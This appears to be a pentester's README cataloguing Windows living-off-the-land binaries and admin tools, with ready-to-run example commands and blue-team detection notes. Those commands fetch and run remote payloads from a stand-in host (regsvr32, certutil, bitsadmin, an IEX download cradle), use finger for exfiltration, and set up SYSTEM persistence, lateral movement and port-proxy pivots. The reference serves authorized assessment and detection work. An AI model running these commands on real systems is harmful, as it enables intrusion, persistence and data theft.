# LOLBAS / Living-off-the-Land Admin Tool Abuse

Reference notes on native Windows binaries and admin tools that can be repurposed during
an authorized assessment — i.e. "Living Off the Land Binaries And Scripts" (LOLBAS) plus
ordinary sysadmin tools (PsExec, WMIC, dsquery, etc.) whose *expected* behavior doubles as
a useful technique. These are things I actually reach for on engagements, not an exhaustive
copy of https://lolbas-project.github.io — check that site and
https://gtfobins.github.io (Linux side) for the full, maintained catalog.

Each section: **Tool** → **Legit purpose** → **Abuse / pentest use** → **Example** →
**Detection notes** (what a blue team should be watching for, since half of this work is
telling the client how to catch it).

---

## Execution (proxied binary execution)

| Tool | Legit purpose | Abuse use | Example |
|---|---|---|---|
| `mshta.exe` | Runs HTA applications | Executes inline VBScript/JScript, bypasses some AppLocker rules | `mshta vbscript:Execute("CreateObject(""Wscript.Shell"").Run ""calc.exe"":close")` |
| `regsvr32.exe` | Registers COM DLLs | "Squiblydoo" — loads a remote `.sct` scriptlet, no file touches disk | `regsvr32 /s /n /u /i:http://host/file.sct scrobj.dll` |
| `rundll32.exe` | Loads exported DLL functions | Runs arbitrary exported function, incl. `javascript:` protocol handler | `rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.write()` |
| `msbuild.exe` | Compiles .NET projects | Executes inline C#/task XML embedded in a `.csproj`/`.xml`, signed MS binary | `msbuild.exe payload.csproj` |
| `installutil.exe` | Installs .NET assemblies | Runs code from `[System.ComponentModel.RunInstaller]` attributed class on "install" | `installutil.exe /logfile= /LogToConsole=false /U payload.dll` |
| `regasm.exe` / `regsvcs.exe` | Registers .NET COM assemblies | Same idea as installutil — executes code from attributed classes | `regasm.exe /U payload.dll` |
| `cscript.exe` / `wscript.exe` | Runs VBScript/JScript | Runs arbitrary `.vbs`/`.js`, often paired with WMI persistence | `cscript //B //Nologo payload.vbs` |
| `wmic.exe` | WMI command line | `process call create`, remote execution, format-based script execution (`wmic os get /format:evil.xsl`) | `wmic process call create "cmd /c whoami"` |

Most of these are MS-signed and sit in a default allowlist, so they're the first thing to
check when a client claims application whitelisting blocks everything.

## Download / transfer-only tools (proxied download / exfil)

| Tool | Legit purpose | Abuse use | Example |
|---|---|---|---|
| `certutil.exe` | Manages certs/CAs | Downloads a file (`-urlcache`) and base64 encodes/decodes it | `certutil -urlcache -split -f http://host/file.exe out.exe` |
| `bitsadmin.exe` / BITS jobs | Background file transfer | Queues a stealthy, throttled download that survives reboots | `bitsadmin /transfer job /download /priority normal http://host/file.exe C:\Windows\Temp\file.exe` |
| `finger.exe` | Legacy finger protocol client | Abused as a crude data-exfil/C2 channel over port 79 | `finger user@host` carrying base64 in the username field |
| `curl.exe` / `tar.exe` (Win10 1803+) | Built-in now on modern Windows | Direct download/extract without touching PowerShell | `curl.exe -o out.exe http://host/file.exe` |
| PowerShell `IEX (New-Object Net.WebClient).DownloadString(...)` | Fileless script execution | Classic download-cradle, still works, still logged by AMSI/ScriptBlock logging | — |

Worth noting for the report: `certutil` and `bitsadmin` downloads rarely show up in
naive "did they use PowerShell" detections, which is exactly why they're still useful
for showing a client a gap in their EDR/logging coverage.

## Admin-tool "expected behavior" abuse (not strictly LOLBAS, but same category of trick)

| Tool | Legit purpose | Abuse use | Example |
|---|---|---|---|
| `PsExec.exe` | Remote process execution (Sysinternals) | Lateral movement with valid creds; drops a service, runs as SYSTEM | `PsExec.exe \\target -u domain\user -p pass cmd` |
| WinRM / `Invoke-Command` | Remote PowerShell management | Same creds, less likely to be flagged as "hacking tool" than PsExec since it's a native feature | `Invoke-Command -ComputerName target -Credential $cred -ScriptBlock {whoami}` |
| `sc.exe` | Service control | Remote service creation for execution/persistence (`sc \\target create ... binPath=`) | `sc \\target create evilsvc binPath= "cmd /c calc.exe"` |
| `schtasks.exe` | Scheduled tasks | Remote task creation for execution/persistence, runs as SYSTEM by default | `schtasks /create /s target /tn evil /tr C:\payload.exe /sc onstart /ru SYSTEM` |
| `dsquery.exe` / `dsget.exe` | AD object query (RSAT) | Fast, no-module AD recon on a host without RSAT fully installed | `dsquery user -limit 0 \| dsget user -memberof` |
| `ldifde.exe` / `csvde.exe` | AD import/export | Bulk-dump directory objects (users, groups, computers, SPNs) without needing PowerShell AD module | `csvde -f dump.csv -r "(objectClass=user)"` |
| `dnscmd.exe` | DNS server management | WPAD/DNS record abuse, zone enumeration, or (with rights) adding a record for relay/poisoning setups | `dnscmd /zoneprint domain.local` |
| `netsh.exe` | Network config | Port-forward/proxy relay (`interface portproxy`), firewall rule changes for pivoting | `netsh interface portproxy add v4tov4 listenport=8080 connectaddress=target connectport=80` |
| `at.exe` legacy / Task Scheduler COM | Scheduling | Same persistence angle as schtasks, older hosts only | — |

This tier matters for the report narrative: these aren't "malware," they're the client's
own admin tools doing exactly what they're designed to do — which is the point when
explaining why allowlisting alone (vs. behavioral/EDR detection) doesn't stop an assumed-
breach operator.

## Detection notes (for the report / blue-team debrief)

- Enable **PowerShell Script Block Logging + Module Logging** (Event ID 4104) — catches
  the `IEX`/download-cradle pattern even when obfuscated.
- **Sysmon** Event ID 1 (process creation) with command-line auditing is the single
  highest-value control here — every example above is a command line, and most are
  unusual enough (`regsvr32 /i:http...`, `certutil -urlcache`) to alert on directly.
- Flag **parent/child anomalies**: `wmic.exe`/`mshta.exe`/`regsvr32.exe` spawning
  `cmd.exe` or `powershell.exe` is rarely legitimate.
- **Network egress** from `certutil.exe`, `bitsadmin.exe`, and `finger.exe` specifically —
  these binaries making HTTP(S) calls is itself a strong indicator.
- Cross-reference against the live LOLBAS project (https://lolbas-project.github.io) —
  it's actively maintained and tags entries by command type (Execute / Download / etc.),
  which maps directly to the categories above.

## Scripts in this folder

- `Find-LOLBAS.ps1` — checks which of the binaries above exist and are on
  `PATH` on the current host, before picking a technique.
- `Get-DefenseStatus.ps1` — quick check of Defender/AV status and whether
  Script Block Logging is enabled, so you know roughly what's watching.

## See also

- `../ActiveDirectory/` — AD-specific scripts (this file's `dsquery`/`ldifde`/`dnscmd`
  rows complement those)
- `../Linux/` — the Linux-side equivalent of this folder (local enum/privesc checks)
- `../Windows/` — compiled helper tools (PsExec companions, packet capture, YARA)
  plus local enum/privesc-check scripts
